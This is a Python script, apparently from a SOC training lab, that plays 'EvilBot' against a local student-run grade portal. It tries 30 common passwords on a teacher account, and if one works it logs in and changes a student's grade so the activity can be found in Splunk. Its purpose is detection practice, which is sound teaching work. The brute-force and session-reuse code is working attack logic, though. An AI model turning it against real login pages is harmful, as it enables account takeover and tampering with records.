#!/usr/bin/env python3
"""The "hacker" for SOC Lab week 2. Attacks YOUR OWN grade portal only
(http://localhost:8091), so you can catch it in Splunk afterwards.

What it does, like a real attacker:
 1. Guesses the teacher's password again and again (a "brute force" attack).
 2. If a guess works, logs in as the teacher and changes Ali's grade.

Start it with 2-RUN-ATTACK.bat (or: python attack.py) while the portal runs.
"""
import sys
import time
import urllib.error
import urllib.request
from urllib.parse import urlencode

TARGET = "http://127.0.0.1:8091"
VICTIM = "mr.smith"
# The 30 most common passwords people use (a real list has millions).
GUESSES = [
    "123456", "password", "123456789", "12345678", "12345", "qwerty", "abc123",
    "football", "1234567", "monkey", "111111", "letmein", "1234", "dragon",
    "baseball", "iloveyou", "trustno1", "princess", "admin", "welcome",
    "master", "hello", "freedom", "whatever", "qazwsx", "shadow", "superman",
    "michael", "sunshine", "password1",
]
# Real attack tools announce themselves like this; it shows up in the logs.
AGENT = "EvilBot/1.0 (password guesser)"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None  # we want to see the 303 answer ourselves


opener = urllib.request.build_opener(NoRedirect)


def post(path, fields, cookie=""):
    headers = {"User-Agent": AGENT, "Content-Type": "application/x-www-form-urlencoded"}
    if cookie:
        headers["Cookie"] = cookie
    req = urllib.request.Request(TARGET + path, data=urlencode(fields).encode(), headers=headers, method="POST")
    try:
        with opener.open(req, timeout=5) as r:
            return r.status, r.headers
    except urllib.error.HTTPError as e:
        return e.code, e.headers


def say(text, pause=0.8):
    print(text)
    sys.stdout.flush()
    time.sleep(pause)


def main():
    say("=" * 60, 0)
    say(" EvilBot: attacking YOUR grade portal at " + TARGET, 0)
    say("=" * 60, 0)
    try:
        urllib.request.urlopen(TARGET + "/", timeout=3).read()
    except Exception:
        say("")
        say("The portal is not running. Start 1-START-PORTAL.bat first, then run this again.", 0)
        return
    say("Opening the Security Monitor in your browser: watch the attack there!")
    try:
        import webbrowser
        webbrowser.open(TARGET.replace("127.0.0.1", "localhost") + "/monitor")
    except Exception:
        pass
    for n in (5, 4, 3, 2, 1):
        say("  attack starts in %d..." % n, 1)
    say("")
    say("Target account: %s (the teacher, who can change grades)" % VICTIM)
    say("Trying the %d most common passwords..." % len(GUESSES))
    say("")
    cookie = ""
    blocked = 0
    for i, guess in enumerate(GUESSES, 1):
        status, headers = post("/login", {"username": VICTIM, "password": guess})
        if status == 403:
            blocked += 1
            say("  try %2d: %-12s -> BLOCKED: the account is locked!" % (i, guess), 0.4)
            if blocked >= 6:
                say("")
                say("The portal locked the account. The attack FAILED. Your fix works!")
                return
            continue
        if status == 303:
            cookie = (headers.get("Set-Cookie") or "").split(";")[0]
            say("  try %2d: %-12s -> IT WORKED!" % (i, guess), 0.3)
            break
        say("  try %2d: %-12s -> wrong" % (i, guess), 0.25)
    if not cookie:
        say("")
        say("No password worked. The teacher picked a strong one this time.")
        return
    say("")
    say("EvilBot is now logged in as the teacher.")
    say("Changing Ali's grade in 'CYS 7500 SOC Operations' to A ...")
    status, _ = post("/grade", {"student": "ali", "course": "CYS 7500 SOC Operations", "grade": "A"}, cookie)
    if status == 200:
        say("Done. Ali's grade was changed. Nobody noticed... or did they?")
    else:
        say("The grade change was refused (status %d)." % status)
    say("")
    say("Your job now: find this attack in Splunk. Follow STEP 4 in the guide.", 0)


if __name__ == "__main__":
    main()
